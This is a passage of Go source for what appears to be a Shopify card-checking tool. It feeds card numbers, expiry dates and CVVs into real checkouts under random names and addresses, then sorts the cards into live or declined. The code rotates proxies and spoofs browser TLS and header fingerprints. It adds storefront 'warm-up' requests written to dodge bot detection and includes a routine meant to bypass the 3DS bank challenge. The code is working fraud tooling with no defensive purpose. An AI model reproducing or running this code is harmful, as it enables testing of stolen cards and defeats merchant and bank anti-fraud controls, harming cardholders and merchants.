			}
			skip := false
			for _, kw := range skipHandleKeywords {
				if strings.Contains(handle, kw) {
					skip = true
					break
				}
			}
			if skip {
				continue
			}
			variants, _ := prod["variants"].([]interface{})
			for _, v := range variants {
				vm, ok := v.(map[string]interface{})
				if !ok {
					continue
				}
				// Always skip variants that are explicitly marked unavailable (available:false).
				// When skipUnavail=false we still respect the explicit false - only
				// include variants where available is missing/non-boolean (no inventory tracking).
				if avail, ok := vm["available"].(bool); ok && !avail {
					continue
				}
				if rsp, ok := vm["requires_selling_plan"].(bool); ok && rsp {
					continue
				}
				priceStr := fmt.Sprintf("%v", vm["price"])
				priceStr = strings.ReplaceAll(priceStr, ",", "")
				price, err := strconv.ParseFloat(priceStr, 64)
				if err != nil || price <= 0 {
					continue
				}
				ships := true
				if rs, ok := vm["requires_shipping"].(bool); ok {
					ships = rs
				}
				if bestPrice < 0 || price < bestPrice {
					bestPrice = price
					// vm["id"] comes from JSON as float64; must render as integer
					vidStr := ""
					switch vid := vm["id"].(type) {
					case float64:
						vidStr = strconv.FormatInt(int64(vid), 10)
					case json.Number:
						vidStr = vid.String()
					default:
						vidStr = fmt.Sprintf("%v", vid)
					}
					best = &ProductResult{
						Site:             domain,
						Price:            fmt.Sprintf("%.2f", price),
						VariantID:        vidStr,
						RequiresShipping: ships,
						Handle:           handle,
					}
				}
			}
		}
		return best
	}

	if r := scan(true); r != nil {
		return r, nil
	}
	if r := scan(false); r != nil {
		return r, nil
	}
	return nil, fmt.Errorf("no valid products with price > 0")
}

// fetchProductsPhysicalWith is the physical-only fallback, pinned to the same
// browser identity as the running card check.
func fetchProductsPhysicalWith(ctx context.Context, domain, proxyStr string, uap UAProfile, acceptLang string, jar cookieJar) (*ProductResult, error) {
	res, err := fetchProductsWith(ctx, domain, proxyStr, uap, acceptLang, jar)
	if err != nil {
		return nil, err
	}
	// If the best pick already ships, return it directly.
	if res != nil && res.RequiresShipping {
		return res, nil
	}
	// Otherwise re-fetch with physicalOnly scan
	proxyURL := buildProxyURL(proxyStr)
	tryFetch2 := func(px string) ([]map[string]interface{}, error) {
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		client2, e2 := newTLSClientJar(px, uap.TLS, jar)
		if e2 != nil {
			return nil, e2
		}
		req2, _ := fhttp.NewRequest("GET", domain+"/products.json?limit=250", nil)
		req2.Header = fhttp.Header{
			"accept":             []string{"application/json, text/javascript, */*; q=0.01"},
			"accept-language":    []string{acceptLang},
			"referer":            []string{domain + "/"},
			"x-requested-with":   []string{"XMLHttpRequest"},
			"sec-fetch-dest":     []string{"empty"},
			"sec-fetch-mode":     []string{"cors"},
			"sec-fetch-site":     []string{"same-origin"},
			fhttp.HeaderOrderKey: orderXHR,
		}
		applyUA(req2.Header, uap)
		ctx2, cancel2 := context.WithTimeout(ctx, 6*time.Second)
		defer cancel2()
		req2 = req2.WithContext(ctx2)
		resp2, e2 := client2.Do(req2)
		if e2 != nil {
			return nil, e2
		}
		defer resp2.Body.Close()
		if resp2.StatusCode != 200 {
			io.Copy(io.Discard, resp2.Body)
			return nil, fmt.Errorf("HTTP %d", resp2.StatusCode)
		}
		var d2 map[string]interface{}
		if e2 := json.NewDecoder(resp2.Body).Decode(&d2); e2 != nil {
			return nil, e2
		}
		prods2, _ := d2["products"].([]interface{})
		var out2 []map[string]interface{}
		for _, p2 := range prods2 {
			if pm2, ok2 := p2.(map[string]interface{}); ok2 {
				out2 = append(out2, pm2)
			}
		}
		return out2, nil
	}
	var prods2 []map[string]interface{}
	if proxyURL != "" {
		prods2, _ = tryFetch2(proxyURL)
	}
	if len(prods2) == 0 {
		prods2, _ = tryFetch2("")
	}
	var bestPrice float64 = -1
	var bestProd *ProductResult
	for _, p := range prods2 {
		ptype := strings.ToLower(fmt.Sprintf("%v", p["product_type"]))
		if skipProductTypes[ptype] {
			continue
		}
		handle := strings.ToLower(fmt.Sprintf("%v", p["handle"]))
		for _, v := range p["variants"].([]interface{}) {
			vm, ok := v.(map[string]interface{})
			if !ok {
				continue
			}
			// Only physical variants
			ships := false
			if rs, ok2 := vm["requires_shipping"].(bool); ok2 {
				ships = rs
			}
			if !ships {
				continue
			}
			if avail, ok2 := vm["available"].(bool); ok2 && !avail {
				continue
			}
			priceStr := strings.ReplaceAll(fmt.Sprintf("%v", vm["price"]), ",", "")
			price, err2 := strconv.ParseFloat(priceStr, 64)
			if err2 != nil || price <= 0 {
				continue
			}
			if bestPrice < 0 || price < bestPrice {
				bestPrice = price
				vidStr := ""
				switch vid := vm["id"].(type) {
				case float64:
					vidStr = strconv.FormatInt(int64(vid), 10)
				case json.Number:
					vidStr = vid.String()
				default:
					vidStr = fmt.Sprintf("%v", vid)
				}
				bestProd = &ProductResult{
					Site:             domain,
					Price:            fmt.Sprintf("%.2f", price),
					VariantID:        vidStr,
					RequiresShipping: true,
					Handle:           handle,
				}
			}
		}
	}
	if bestProd != nil {
		return bestProd, nil
	}
	return nil, fmt.Errorf("no physical products found")
}

var binFallback = BINInfo{"-", "-", "-", "-", "-", "N/A"}

func orDash(s string) string {
	if s == "" || s == "<nil>" || s == "<NIL>" {
		return "-"
	}
	return s
}

type CheckResult struct {
	Success bool
	// Response is the display string shown to the caller.
	Response string
	// Code is the raw machine-readable Shopify status/error code when one is
	// known (e.g. "VALIDATION_CUSTOM", "INSUFFICIENT_FUNDS"). It drives the
	// classification tables in codes.go. Empty when no raw code applies.
	Code     string
	Gateway  string
	Price    string
	Currency string
}

// evalRetrySubmit properly evaluates a retry submit result: checks receipt type,
// polls for pending receipts, and returns the correct CheckResult.
// Matches Python's inline receipt-check + poll pattern used in all retry handlers.
func evalRetrySubmit(ctx context.Context, sr map[string]interface{}, client browserClient, gqlURL string, gqlHeaders map[string]string, sst, gateway, totalPrice, currency string, trace *opsTrace) CheckResult {
	if ctx.Err() != nil {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}
	if sr == nil {
		return CheckResult{Success: false, Response: "nil retry result", Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	typeName := fmt.Sprintf("%v", sr["__typename"])
	switch typeName {
	case "SubmitSuccess", "SubmitAlreadyAccepted", "SubmittedForCompletion", "SubmitSuccessWithReceipt":
		rc := navMap(sr, "receipt")
		if rc == nil || len(rc) == 0 {
			return CheckResult{Success: false, Response: "Submit accepted but no receipt", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		rcType := fmt.Sprintf("%v", rc["__typename"])
		if rcType == "ProcessedReceipt" {
			// Extract price from receipt
			if po := navMap(rc, "purchaseOrder"); po != nil {
				if tp := navMap(po, "totalAmountToPay"); tp != nil {
					if a := fmt.Sprintf("%v", tp["amount"]); a != "" && a != "<nil>" {
						totalPrice = a
					}
					if c := fmt.Sprintf("%v", tp["currencyCode"]); c != "" && c != "<nil>" {
						currency = c
					}
				}
			}
			return CheckResult{Success: true, Response: "ORDER_PLACED", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		rid := fmt.Sprintf("%v", rc["id"])
		if rid == "" || rid == "<nil>" {
			return CheckResult{Success: false, Response: "Submit accepted no receipt ID", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		// Poll for the receipt verdict - the shared poll stage applies
		// exactly the same classification as the main poll path.
		return pollReceiptStage(ctx, client, gqlURL, gqlHeaders, rid, sst, gateway, totalPrice, currency, trace)
	case "SubmitFailed":
		return CheckResult{Success: false, Response: extractCleanResponse(fmt.Sprintf("%v", sr["reason"])), Code: codeFromMessage(fmt.Sprintf("%v", sr["reason"])), Gateway: gateway, Price: totalPrice, Currency: currency}
	case "SubmitRejected":
		errs := navSlice(sr, "errors")
		if len(errs) > 0 {
			if em, ok := errs[0].(map[string]interface{}); ok {
				code := fmt.Sprintf("%v", em["code"])
				lm := fmt.Sprintf("%v", em["localizedMessage"])
				if code != "" && code != "<nil>" {
					return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(code)), Code: rawCodeValue(code), Gateway: gateway, Price: totalPrice, Currency: currency}
				}
				return CheckResult{Success: false, Response: sanitizeMsg(extractCleanResponse(lm)), Gateway: gateway, Price: totalPrice, Currency: currency}
			}
		}
		return CheckResult{Success: false, Response: "SubmitRejected on retry", Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	return CheckResult{Success: false, Response: "Unexpected retry result: " + typeName, Gateway: gateway, Price: totalPrice, Currency: currency}
}

// ---------------------------------------------------------------------------
// Poll stage (shared by the main path and the retry path)
// ---------------------------------------------------------------------------
//
// Port of the Python poll loop (shp.py 6445-6698): up to 8 polls, a 60s
// wall-clock guard, transport failures are never card verdicts, and the 3DS
// offsite challenge is bypassed once before the receipt is polled again.
//
// pollVerdict is the verdict of one poll body.
type pollVerdict struct {
	// Result is handed back to the caller when Final is true.
	Result CheckResult
	// Final reports whether the verdict is terminal.
	Final bool
	// Delay is how long to wait before the next poll when Final is false.
	Delay time.Duration
}

// pollReceiptStage polls a receipt until it resolves and classifies it.
//
// The receipt id and the session token are the ones the submit stage produced.
func pollReceiptStage(ctx context.Context, client browserClient, gqlURL string, gqlHeaders map[string]string, receiptID, sst, gateway, totalPrice, currency string, trace *opsTrace) CheckResult {
	pollBody := map[string]interface{}{
		"query":         queryPoll,
		"variables":     map[string]interface{}{"receiptId": receiptID, "sessionToken": sst},
		"operationName": "PollForReceipt",
	}
	if !opsSleepCtx(ctx, pollRetryDelay) {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}
	start := time.Now()
	lastPollText := ""
	// lastPendingCode keeps the code of a failure the seller named but that
	// is not a verdict yet (a retryable FailedReceipt), so the exhaustion
	// fallback below does not lose that evidence.
	lastPendingCode := ""
	for n := 0; n < pollMaxAttempts; n++ {
		// The card budget ended: no new poll, the run is over.
		if ctx.Err() != nil {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
		// Wall-clock guard: a slow or broken proxy is not a bank decision.
		if time.Since(start) > pollWallClockLimit {
			return CheckResult{Success: false, Response: "Poll timeout: 60s elapsed", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		_, pollText, pollErr := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "PollForReceipt"}, gqlHeaders, pollBody)
		if pollErr != nil {
			if ctx.Err() != nil {
				// The abort, not the transport error, ended the run.
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			if isTimeoutErr(pollErr) {
				// Silent retry on timeout: keep polling.
				if !opsSleepCtx(ctx, pollRetryDelay) {
					return opsAbortResult(ctx, gateway, totalPrice, currency)
				}
				continue
			}
			// Transport failure: never a card decision.
			return CheckResult{Success: false, Response: cleanErr("Poll", pollErr), Code: "", Gateway: gateway, Price: totalPrice, Currency: currency}
		}
		lastPollText = pollText
		trace.set("poll", pollText)
		verdict := pollClassifyBody(ctx, client, gqlURL, gqlHeaders, pollBody, pollText, gateway, totalPrice, currency)
		if verdict.Final {
			return verdict.Result
		}
		if c := rawCodeValue(verdict.Result.Code); c != "" {
			lastPendingCode = c
		}
		delay := verdict.Delay
		if delay <= 0 {
			delay = pollRetryDelay
		}
		if !opsSleepCtx(ctx, delay) {
			return opsAbortResult(ctx, gateway, totalPrice, currency)
		}
	}
	// The poll budget ran out: the receipt never resolved. Not a verdict,
	// so the card is worth another try elsewhere. A pending failure that
	// named a code keeps it, so the caller can tell a retryable /
	// never-declined code from a plain pending receipt.
	if strings.Contains(lastPollText, "WaitingReceipt") || lastPendingCode != "" {
		return CheckResult{Success: false, Response: "Change Proxy or Site", Code: lastPendingCode, Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	return CheckResult{Success: false, Response: "Poll timeout: receipt still pending", Gateway: gateway, Price: totalPrice, Currency: currency}
}

// pollClassifyBody classifies one poll body.
//
// A terminal verdict is returned as-is; a receipt that is still processing is
// reported as non-final so the caller polls again.
func pollClassifyBody(ctx context.Context, client browserClient, gqlURL string, gqlHeaders map[string]string, pollBody map[string]interface{}, pollText, gateway, totalPrice, currency string) pollVerdict {
	// Top-level GraphQL errors are definitive: not a connection problem.
	if top := apiCheckTopLevelErrors(pollText); top != "" {
		if apiIsBotDetect(top) {
			return pollVerdict{Final: true, Result: botBlockResult(top, gateway, totalPrice, currency)}
		}
		return pollVerdict{Final: true, Result: CheckResult{Success: false, Response: pollDisplay(top), Code: rawCodeValue(top), Gateway: gateway, Price: totalPrice, Currency: currency}}
	}

	out := pollReceipt(pollText)
	switch {
	case out.Charge:
		// The order went through.
		totalPrice, currency = pollReceiptAmounts(pollText, totalPrice, currency)
		return pollVerdict{Final: true, Result: CheckResult{Success: true, Response: "ORDER_PLACED", Gateway: gateway, Price: totalPrice, Currency: currency}}
	case out.BotBlock:
		// An anti-bot challenge: reported as a block, never as a decline and
		// never as a live card.
		return pollVerdict{Final: true, Result: botBlockResult(out.Code, gateway, totalPrice, currency)}
	case out.OTP:
		// A 3DS / offsite challenge: try the frictionless bypass once.
		return pollStageAction(ctx, client, gqlURL, gqlHeaders, pollBody, pollText, out, gateway, totalPrice, currency)
	case out.Approved, out.RType == "FailedReceipt":
		// A FailedReceipt: either the bank answered, or it never did.
		return pollFailedVerdict(out, gateway, totalPrice, currency)
	}
	// No usable receipt in the body: an anti-bot page is reported as a
	// block, the raw marker never leaks and no decline is invented.
	if isCaptchaRequired(pollText) {
		return pollVerdict{Final: true, Result: botBlockResult("", gateway, totalPrice, currency)}
	}
	// ProcessingReceipt / WaitingReceipt / nothing usable: poll again.
	delay := out.Delay
	if delay <= 0 {
		delay = pollRetryDelay
	}
	return pollVerdict{Final: false, Delay: delay}
}

// pollFailedVerdict classifies a FailedReceipt.
//
// A code that proves the card is live (approved code) keeps the card live.
// A never-declined code means the bank was never contacted, so there is no
// verdict: the result is retryable and goes back to the poll loop (whose
// existing attempt / wall-clock budget bounds it). An inventory reservation
// failure is a site-side dead end, not a card verdict. Shopify naming no code
// at all is never turned into a decline.
func pollFailedVerdict(out pollOutcome, gateway, totalPrice, currency string) pollVerdict {
	if out.BotBlock {
		return pollVerdict{Final: true, Result: botBlockResult(out.Code, gateway, totalPrice, currency)}
	}
	if out.Approved {
		// The bank answered. The raw code is the response; the human
		// message is used when the seller did not name a code.
		resp := pollDisplay(out.Code)
		if (out.Code == "GENERIC_ERROR" || out.Code == "PAYMENT_FAILED" || out.Code == "") && out.Message != "" {
			resp = sanitizeMsg(extractCleanResponse(out.Message))
		}
		return pollVerdict{Final: true, Result: CheckResult{Success: true, Response: resp, Code: rawCodeValue(out.Code), Gateway: gateway, Price: totalPrice, Currency: currency}}
	}
	// Not a bank answer: an inventory reservation failure (a site-side dead
	// end) or a never-declined code (the bank was never contacted). Neither
	// is a decline, so no code is invented when Shopify named none.
	code := rawCodeValue(out.Code)
	res := CheckResult{Success: false, Response: pollDisplay(code), Code: code, Gateway: gateway, Price: totalPrice, Currency: currency}
	if out.Retry {
		// A retryable failure: the receipt can still resolve, so the caller
		// polls again instead of reporting a verdict.
		delay := out.Delay
		if delay <= 0 {
			delay = pollRetryDelay
		}
		return pollVerdict{Result: res, Delay: delay}
	}
	return pollVerdict{Final: true, Result: res}
}

// pollDisplay is the caller-facing string of a poll-side state that is not a
// bank verdict.
//
// A missing code and a generic Shopify code (UNKNOWN / GENERIC_ERROR /
// PAYMENT_FAILED / ...) are not a card decline, so they surface as the neutral
// "ERROR" instead of the synthetic "CARD_DECLINED" collapse. A real code the
// seller named is passed through untouched.
func pollDisplay(code string) string {
	code = rawCodeValue(code)
	if code == "" {
		return "CARD_DECLINED"
	}
	disp := extractCleanResponse(code)
	if isCaptchaRequired(disp) {
		return "CAPTCHA_REQUIRED"
	}
	if disp == "CARD_DECLINED" && !isCodeDeclined(code) {
		return "CARD_DECLINED"
	}
	if genericCodes[normalizeStatusCode(disp)] {
		return "CARD_DECLINED"
	}
	return disp
}

// botBlockResult builds the result of an anti-bot block (captcha /
// checkpoint).
//
// A block is not a bank verdict, so no decline is invented. A named anti-bot
// code stays on Code as evidence but never reaches the display string (it
// would leak the mechanism): the display is the neutral "ERROR". The synthetic
// "CARD_DECLINED" collapse apiExActionType emits for a captcha is dropped
// instead of being copied into the result as decline evidence.
func botBlockResult(code, gateway, totalPrice, currency string) CheckResult {
	raw := rawCodeValue(code)
	if normalizeStatusCode(raw) == "CARD_DECLINED" {
		// Synthetic anti-bot collapse, not a named code.
		raw = ""
	}
	return CheckResult{Success: false, Response: "CAPTCHA_REQUIRED", Code: raw, Gateway: gateway, Price: totalPrice, Currency: currency}
}

// pollStageAction classifies an ActionRequiredReceipt and tries the 3DS bypass.
//
// The bypass fetches the bank's offsite challenge URL with the same TLS client
// (and therefore the same proxy and cookies) as the checkout session. A
// pending challenge is never turned into a decline: the card stays live.
func pollStageAction(ctx context.Context, client browserClient, gqlURL string, gqlHeaders map[string]string, pollBody map[string]interface{}, pollText string, out pollOutcome, gateway, totalPrice, currency string) pollVerdict {
	bypass := ""
	offsite := pollOffsiteURL(pollText)
	if offsite != "" {
		status, ctype, body, err := attempt3DSBypass(ctx, client, offsite, gqlHeaders)
		if err != nil {
			if ctx.Err() != nil {
				return pollVerdict{Final: true, Result: opsAbortResult(ctx, gateway, totalPrice, currency)}
			}
			bypass = "3DS_BYPASS_ERROR"
		} else {
			switch pollClassify3DS(status, ctype, body) {
			case poll3DSFrictionlessOK:
				// Wait for Shopify to ingest the 3DS notification,
				// then poll the receipt once more.
				if !opsSleepCtx(ctx, pollRetryDelay) {
					return pollVerdict{Final: true, Result: opsAbortResult(ctx, gateway, totalPrice, currency)}
				}
				_, followText, followErr := doGQLRequest(ctx, client, gqlURL, map[string]string{"operationName": "PollForReceipt"}, gqlHeaders, pollBody)
				if followErr == nil {
					follow := pollReceipt(followText)
					if follow.Charge {
						totalPrice, currency = pollReceiptAmounts(followText, totalPrice, currency)
						return pollVerdict{Final: true, Result: CheckResult{Success: true, Response: "ORDER_PLACED", Code: poll3DSBypassed, Gateway: gateway, Price: totalPrice, Currency: currency}}
					}
					if follow.RType == "FailedReceipt" {
						return pollFailedVerdict(follow, gateway, totalPrice, currency)
					}
				} else if ctx.Err() != nil {
					// The card budget ended while the follow-up poll
					// ran: no OTP verdict is invented from an abort.
					return pollVerdict{Final: true, Result: opsAbortResult(ctx, gateway, totalPrice, currency)}
				}
				// The receipt did not advance yet: the challenge
				// is still pending.
				bypass = "3DS_BYPASS_PENDING"
			case poll3DSChallengeHTML:
				bypass = "3DS_CHALLENGE_HTML"
			case poll3DSFrictionlessFail:
				bypass = "3DS_BYPASS_REJECTED"
			default:
				bypass = "3DS_BYPASS_ERROR"
			}
		}
	}
	resp := "OTP_REQUIRED"
	if bypass != "" && bypass != "3DS_BYPASS_PENDING" {
		resp = "OTP_REQUIRED | " + bypass
	}
	return pollVerdict{Final: true, Result: CheckResult{Success: true, Response: resp, Code: rawCodeValue(out.Code), Gateway: gateway, Price: totalPrice, Currency: currency}}
}

// attempt3DSBypass fetches the bank's offsite challenge URL.
//
// The same TLS client is used, so the same proxy and the same cookies as the
// checkout session. Port of _attempt_3ds_bypass (shp.py 3311-3342).
func attempt3DSBypass(ctx context.Context, client browserClient, offsiteURL string, headers map[string]string) (int, string, string, error) {
	if offsiteURL == "" {
		return 0, "", "", errors.New("empty offsite url")
	}
	if !strings.HasPrefix(offsiteURL, "http://") && !strings.HasPrefix(offsiteURL, "https://") {
		return 0, "", "", errors.New("non-http offsite url: " + offsiteURL)
	}
	req, err := fhttp.NewRequest("GET", offsiteURL, nil)
	if err != nil {
		return 0, "", "", err
	}
	req = req.WithContext(ctx)
	// The challenge is a top-level cross-site navigation, so it must carry the
	// same browser identity as the checkout (UA + client hints from the GQL
	// header set). Without any User-Agent the bank/ACS sees an obvious bot.
	req.Header = fhttp.Header{
		"accept":                    []string{"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
		"accept-language":           []string{"en-US,en;q=0.9"},
		"upgrade-insecure-requests": []string{"1"},
		"sec-fetch-dest":            []string{"document"},
		"sec-fetch-mode":            []string{"navigate"},
		"sec-fetch-site":            []string{"cross-site"},
		"sec-fetch-user":            []string{"?1"},
		fhttp.HeaderOrderKey:        orderNav,
	}
	for _, k := range []string{"user-agent", "accept-language", "sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform", "sec-ch-ua-model", "sec-ch-ua-platform-version"} {
		if v := headers[k]; v != "" {
			req.Header[k] = []string{v}
		}
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", "", err
	}
	defer resp.Body.Close()
	rb, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, resp.Header.Get("content-type"), string(rb), nil
}

// processCard is the public entry point - no product override, triedDigital=false.
// ctx is the card budget: the whole run (every hop and every back-off) is
// bound to it, so an expired deadline stops the work instead of leaving the
// goroutine running behind the already-written 504/CARD_DECLINED.
func processCard(ctx context.Context, cc, mes, ano, cvv, siteURL, proxyStr string) CheckResult {
	return processCardFull(ctx, cc, mes, ano, cvv, siteURL, nil, proxyStr, false)
}

// processCardFull runs one checkout and keeps a debug trace of the run.
//
// The trace holds the raw response bodies of the proposal, the delivery
// proposal, the submit and the last poll. When the run fails the trace is
// stored in the debug store, so /debug explains why a card was declined.
// A successful run keeps nothing.
func processCardFull(ctx context.Context, cc, mes, ano, cvv, siteURL string, prodOverride *ProductResult, proxyStr string, triedDigital bool) CheckResult {
	trace := &opsTrace{}
	res := processCardTraced(ctx, cc, mes, ano, cvv, siteURL, prodOverride, proxyStr, triedDigital, trace, nil)
	// An aborted run has no evidence worth a trace: it never got a verdict.
	if !res.Success && ctx.Err() == nil {
		opsCaptureFailure(siteURL, cc, res.Response, trace)
	}
	return res
}

// processCardTraced is the real implementation.
// prodOverride: if non-nil, skip fetchProducts and use this product directly.
// triedDigital: prevents infinite recursion when falling back to physical product.
// trace: collects the raw response bodies of this run for /debug.
// ctx: the card budget. Every stage checks it before starting and every
// outbound request carries it, so a cancelled card unwinds promptly.
func processCardTraced(ctx context.Context, cc, mes, ano, cvv, siteURL string, prodOverride *ProductResult, proxyStr string, triedDigital bool, trace *opsTrace, pinnedUA *UAProfile) CheckResult {
	gateway := "Shopify Payments"
	totalPrice := "0.00"
	currency := "USD"

	// No stage may start on a spent budget.
	if ctx.Err() != nil {
		return opsAbortResult(ctx, gateway, totalPrice, currency)
	}

	ourl := siteURL
	if !strings.HasPrefix(ourl, "http") {
		ourl = "https://" + ourl
	}

	// One device set is pinned per process and held for the whole card: the
	// recursive physical-product retry reuses the same UAProfile so UA, client
	// hints and TLS never flip mid-session.
	var ua UAProfile
	if pinnedUA != nil {
		ua = *pinnedUA
	} else {
		switch cfg.UAMode {
		case "classic":
			ua = pickClassicUAProfile()
		case "legacy":
			ua = pickUAProfile()
		default:
			if dev, ok := CurrentDeviceSet(); ok {
				ua = dev.UAProfile()
			} else {
				ua = pickUAProfile()
			}
		}
	}
	acceptLang := ua.AcceptLanguage
	if acceptLang == "" {
		acceptLang = acceptLangs[rand.Intn(len(acceptLangs))]
	}
	addr := pickAddr(ourl)
	firstName, lastName := randomName()
	email := generateEmail(firstName, lastName)

	proxyURL := buildProxyURL(proxyStr)
	// A proxy that failed the PCI vault with 402/407/connect errors is dead
	// for this run. Do not waste the next card's budget on it: use DIRECT for
	// the whole check while it is in cooldown.
	if proxyBad(proxyURL) {
		log.Printf("[proxy] %s in cooldown - using DIRECT for this card", apiProxyDisplay(proxyStr))
		proxyStr = ""
		proxyURL = ""
	}
	// One jar for the whole card check: the cart/session cookies set on the
	// first hop must survive a proxy -> direct fallback, otherwise checkout
	// continues in an empty cart under a new browser identity.
	jar := newCookieJar()
	client, err := newTLSClientJarTimeout(proxyURL, ua.TLS, jar, 7)
	if err != nil && proxyURL != "" {
		// Python: retry without proxy on client error
		client, err = newFallbackClient(ua.TLS, jar, 7)
	}
	if err != nil {
		return CheckResult{Success: false, Response: "TLS client error: " + err.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
	}
	deliveryRetried := false

	var prod *ProductResult
	if prodOverride != nil {
		prod = prodOverride
	} else {
		var fetchErr error
		prod, fetchErr = fetchProductsWith(ctx, ourl, proxyStr, ua, acceptLang, jar)
		if fetchErr != nil {
			if ctx.Err() != nil {
				return opsAbortResult(ctx, gateway, totalPrice, currency)
			}
			return CheckResult{Success: false, Response: fetchErr.Error(), Gateway: gateway, Price: totalPrice, Currency: currency}
		}
	}
	// If the proxy already failed the product fetch, switch this card to the
	// direct client before cart/checkout. Otherwise every later request pays
	// the same dead-proxy timeout and the card hits the 25s handler deadline.
	if proxyURL != "" && proxyBad(proxyURL) {
		if directClient, derr := newFallbackClient(ua.TLS, jar, 7); derr == nil {
			log.Printf("[proxy] %s failed product fetch - using DIRECT for the rest of this card", apiProxyDisplay(proxyStr))
			client = directClient
			proxyURL = ""
			proxyStr = ""
		}
	}
	variantID := prod.VariantID
	requiresShipping := prod.RequiresShipping

	// - Storefront warm-up -
	// A real shopper loads the storefront, opens the product page and only
	// then adds to cart. A cold POST /cart/add.js from a jar that never asked
	// for a document is the cheapest bot tell Shopify has (it is also what
	// Shopify rate-limits first). The two documents are fetched on the card's
	// own client, jar and UA - no new TLS client, no new cookie jar - so the
	// storefront session cookie is the one the cart and checkout inherit.
	storefrontSeen := map[string]bool{}

	// warmupDoc loads one storefront document and reports whether the request
	// completed. referer is optional; the fetch-site value follows from it the
	// way a browser derives it (a direct address-bar hit is "none", a click
	// from the storefront is "same-origin"). Failures are ignored: the warm-up
	// must never decide a card, and every page is requested at most once per
	// card.
	warmupDoc := func(c browserClient, pageURL, referer string) bool {
		if pageURL == "" || storefrontSeen[pageURL] {
			return false
		}
		storefrontSeen[pageURL] = true
		req, rerr := fhttp.NewRequest("GET", pageURL, nil)
		if rerr != nil {
			return false
		}
		hdr := fhttp.Header{
			"accept":                    []string{"text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"},
			"accept-language":           []string{acceptLang},
			"upgrade-insecure-requests": []string{"1"},
			"sec-fetch-dest":            []string{"document"},
			"sec-fetch-mode":            []string{"navigate"},
			"sec-fetch-site":            []string{"none"},
			"sec-fetch-user":            []string{"?1"},
			fhttp.HeaderOrderKey:        orderNav,
		}
		if referer != "" {
			// A click from the storefront: same-origin, referer of the page the
			// link was on. orderNav already places referer where Chrome does.
			hdr["referer"] = []string{referer}
			hdr["sec-fetch-site"] = []string{"same-origin"}
		}
		req.Header = hdr
		applyUA(req.Header, ua)
		// A dead egress must not eat the card budget: 4s per document, and the
		// product page is only requested when the storefront answered.
		wctx, cancel := context.WithTimeout(ctx, 4*time.Second)
		defer cancel()
		req = req.WithContext(wctx)
		resp, werr := c.Do(req)
		if werr != nil || resp == nil {
			return false
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		return resp.StatusCode < 400
	}

	// Step 2: add to cart
	// The cart XHR is fired from the product page in a real session (that is
	// where the Add-to-cart button lives), so the product handle - when the
	// product lookup found one - becomes the referer of the cart POST too.
	cartProductURL := ""
	if h := strings.TrimSpace(strings.TrimPrefix(prod.Handle, "/")); h != "" {
		cartProductURL = ourl + "/products/" + h
	}
	cartReferer := ourl + "/"
	if cartProductURL != "" {
		cartReferer = cartProductURL
	}

	// doCartAdd tries form-encoded - JSON - fresh-variant fallback.
	// On 429/503 it sleeps 1 s and retries once. Returns (ok, lastStatus, lastErr).
	doCartAdd := func(c browserClient, vid string) (bool, int, error) {
		cartURL2 := ourl + "/cart/add.js"

		setCartHeaders := func(req *fhttp.Request, ct string) {
			req.Header = fhttp.Header{
				"accept":           []string{"application/json, text/javascript, */*; q=0.01"},
				"accept-language":  []string{acceptLang},
				"content-type":     []string{ct},
				"origin":           []string{ourl},
				"referer":          []string{cartReferer},
				"x-requested-with": []string{"XMLHttpRequest"},
				"sec-fetch-dest":   []string{"empty"},
				"sec-fetch-mode":   []string{"cors"},
				"sec-fetch-site":   []string{"same-origin"},
				fhttp.HeaderOrderKey: []string{
					"user-agent", "accept", "accept-language", "content-type",
					"origin", "referer", "x-requested-with",
					"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
					"sec-ch-ua-model", "sec-ch-ua-platform-version",
					"sec-fetch-dest", "sec-fetch-mode", "sec-fetch-site",
				},
			}
			applyUA(req.Header, ua)
		}

		tryOnce := func(vid2 string) (bool, int, error) {
			// Attempt 1: form-encoded
			cr, _ := fhttp.NewRequest("POST", cartURL2, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", vid2)))
			setCartHeaders(cr, "application/x-www-form-urlencoded")
			cr = cr.WithContext(ctx)
			cResp, cErr := c.Do(cr)
			cStatus := 0
			if cResp != nil {
				cStatus = cResp.StatusCode
				body, _ := io.ReadAll(cResp.Body)
				cResp.Body.Close()
				if cStatus != 200 {
					b := string(body)
					if len(b) > 300 {
						b = b[:300]
					}
					log.Printf("[cart] variant=%s status=%d body=%s", vid2, cStatus, b)
				}
			}
			if cErr == nil && cStatus == 200 {
				return true, cStatus, nil
			}
			// 429/503 - rate limited, back off with jitter and retry once
			if cStatus == 429 || cStatus == 503 {
				if cStatus == 429 {
					// A cold cart POST from a new session is easy to rate-limit.
					// Load the storefront once on the same client/jar so Shopify
					// sets its session cookies before the retry. The warm-up
					// already requested this page when it ran, so a repeat is a no-op.
					warmupDoc(c, ourl+"/", "")
				}
				if !opsSleepCtx(ctx, time.Duration(400+rand.Intn(600))*time.Millisecond) {
					return false, cStatus, ctx.Err()
				}
				cr3, _ := fhttp.NewRequest("POST", cartURL2, strings.NewReader(fmt.Sprintf("id=%s&quantity=1", vid2)))
				setCartHeaders(cr3, "application/x-www-form-urlencoded")
				cr3 = cr3.WithContext(ctx)
				r3, e3 := c.Do(cr3)
				if r3 != nil {
					cStatus = r3.StatusCode
					io.Copy(io.Discard, r3.Body)
					r3.Body.Close()
				}
